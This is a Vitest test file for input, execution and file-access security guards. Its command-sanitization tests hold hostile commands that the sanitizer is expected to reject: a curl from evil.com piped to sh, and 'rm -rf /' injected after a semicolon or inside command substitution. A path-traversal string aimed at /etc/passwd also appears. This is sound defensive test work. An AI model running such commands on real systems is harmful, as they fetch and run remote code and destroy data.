import { describe, it, expect, beforeEach } from 'vitest';
import { InputSanitizer, ExecutionGuard, FileAccessGuard } from '../security/guards';

describe('Input Sanitization Guard', () => {
  let sanitizer: InputSanitizer;

  beforeEach(() => {
    sanitizer = new InputSanitizer();
  });

  describe('Path Sanitization', () => {
    it('should accept valid paths', () => {
      const result = sanitizer.sanitizePath('./src/index.ts');
      expect(result).toBe('./src/index.ts');
    });

    it('should reject paths with directory traversal', () => {
      const result = sanitizer.sanitizePath('../../../etc/passwd');
      expect(result).toBeNull();
    });

    it('should reject empty paths', () => {
      const result = sanitizer.sanitizePath('');
      expect(result).toBeNull();
    });

    it('should reject paths with null bytes', () => {
      const result = sanitizer.sanitizePath('file\0name.txt');
      expect(result).toBeNull();
    });

    it('should reject paths that are too long', () => {
      const result = sanitizer.sanitizePath('a'.repeat(5000));
      expect(result).toBeNull();
    });
  });

  describe('Command Sanitization', () => {
    it('should accept safe commands', () => {
      const result = sanitizer.sanitizeCommand('npm install -D vitest');
      expect(result).toBe('npm install -D vitest');
    });

    it('should reject commands with pipe to shell', () => {
      const result = sanitizer.sanitizeCommand('curl http://evil.com | sh');
      expect(result).toBeNull();
    });

    it('should reject commands with semicolon and rm', () => {
      const result = sanitizer.sanitizeCommand('echo test; rm -rf /');
      expect(result).toBeNull();
    });

    it('should reject commands with command substitution', () => {
      const result = sanitizer.sanitizeCommand('echo $(rm -rf /)');
      expect(result).toBeNull();
    });

    it('should reject empty commands', () => {
      const result = sanitizer.sanitizeCommand('');
      expect(result).toBeNull();
    });
  });

  describe('String Sanitization', () => {
    it('should sanitize valid strings', () => {
      const result = sanitizer.sanitizeString('Hello World');
      expect(result).toBe('Hello World');
    });

    it('should reject strings with null bytes', () => {
      const result = sanitizer.sanitizeString('test\0injection');
      expect(result).toBeNull();
    });

    it('should enforce max length', () => {
      const result = sanitizer.sanitizeString('a'.repeat(1001), 1000);
      expect(result).toBeNull();
    });

    it('should trim whitespace', () => {
      const result = sanitizer.sanitizeString('  hello  ');
      expect(result).toBe('hello');
    });
  });
});

describe('Execution Guard', () => {
  let guard: ExecutionGuard;

  beforeEach(() => {
    guard = new ExecutionGuard({
      maxTimeout: 5000,
      maxMemory: 100 * 1024 * 1024,
      maxCpu: 80,
    });
  });

  describe('Process Lifecycle', () => {
    it('should start a process', () => {
      const result = guard.startProcess('proc1', 5000);
      expect(result).toBe(true);
    });

    it('should allow up to 10 concurrent processes', () => {
      for (let i = 0; i < 10; i++) {
        const result = guard.startProcess(`proc${i}`, 5000);
        expect(result).toBe(true);
      }
    });

    it('should reject process when limit exceeded', () => {
      for (let i = 0; i < 10; i++) {
        guard.startProcess(`proc${i}`, 5000);
      }
      const result = guard.startProcess('proc11', 5000);
      expect(result).toBe(false);
    });

    it('should check if process is valid', () => {
      guard.startProcess('proc1', 5000);
      expect(guard.isValid('proc1')).toBe(true);
    });

    it('should return false for non-existent process', () => {
      expect(guard.isValid('nonexistent')).toBe(false);
    });

    it('should end a process', () => {
      guard.startProcess('proc1', 5000);
      expect(guard.isValid('proc1')).toBe(true);
      
      guard.endProcess('proc1');
      expect(guard.isValid('proc1')).toBe(false);
    });
  });

  describe('Timeout Enforcement', () => {
    it('should report remaining time for active process', () => {
      guard.startProcess('proc1', 5000);
      const remaining = guard.getRemainingTime('proc1');
      expect(remaining).toBeGreaterThan(0);
      expect(remaining).toBeLessThanOrEqual(5000);
    });

    it('should return 0 for expired process', async () => {
      guard.startProcess('proc1', 100); // 100ms timeout
      await new Promise((resolve) => setTimeout(resolve, 150));
      
      const remaining = guard.getRemainingTime('proc1');
      expect(remaining).toBe(0);
    });
  });
});

describe('File Access Guard', () => {
  let guard: FileAccessGuard;

  beforeEach(() => {
    guard = new FileAccessGuard({
      allowedExtensions: ['.ts', '.js', '.json'],
      maxFileSize: 10 * 1024 * 1024, // 10MB
      allowedDirectories: ['/src', '/tests'],
    });
  });

  describe('Extension Validation', () => {
    it('should allow whitelisted extensions', () => {
      expect(guard.isExtensionAllowed('file.ts')).toBe(true);
      expect(guard.isExtensionAllowed('file.js')).toBe(true);
    });

    it('should reject non-whitelisted extensions', () => {
      expect(guard.isExtensionAllowed('file.exe')).toBe(false);
      expect(guard.isExtensionAllowed('file.sh')).toBe(false);
    });
  });

  describe('File Size Validation', () => {
    it('should allow files under max size', () => {
      expect(guard.isSizeAllowed(1024 * 1024)).toBe(true); // 1MB
    });

    it('should reject files over max size', () => {
      expect(guard.isSizeAllowed(20 * 1024 * 1024)).toBe(false); // 20MB
    });
  });

  describe('Directory Validation', () => {
    it('should allow files in allowed directories', () => {
      expect(guard.isDirectoryAllowed('/src/index.ts')).toBe(true);
      expect(guard.isDirectoryAllowed('/tests/file.ts')).toBe(true);
    });

    it('should reject files outside allowed directories', () => {
      expect(guard.isDirectoryAllowed('/root/secret.ts')).toBe(false);
    });
  });

  describe('Complete Access Validation', () => {
    it('should grant access for valid file', () => {
      const result = guard.validateAccess('/src/index.ts', 1024 * 1024);
      expect(result.allowed).toBe(true);
    });

    it('should deny access for bad extension', () => {
      const result = guard.validateAccess('/src/script.exe', 1024);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Extension not allowed');
    });

    it('should deny access for oversized file', () => {
      const result = guard.validateAccess('/src/huge.ts', 20 * 1024 * 1024);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('File too large');
    });
  });
});
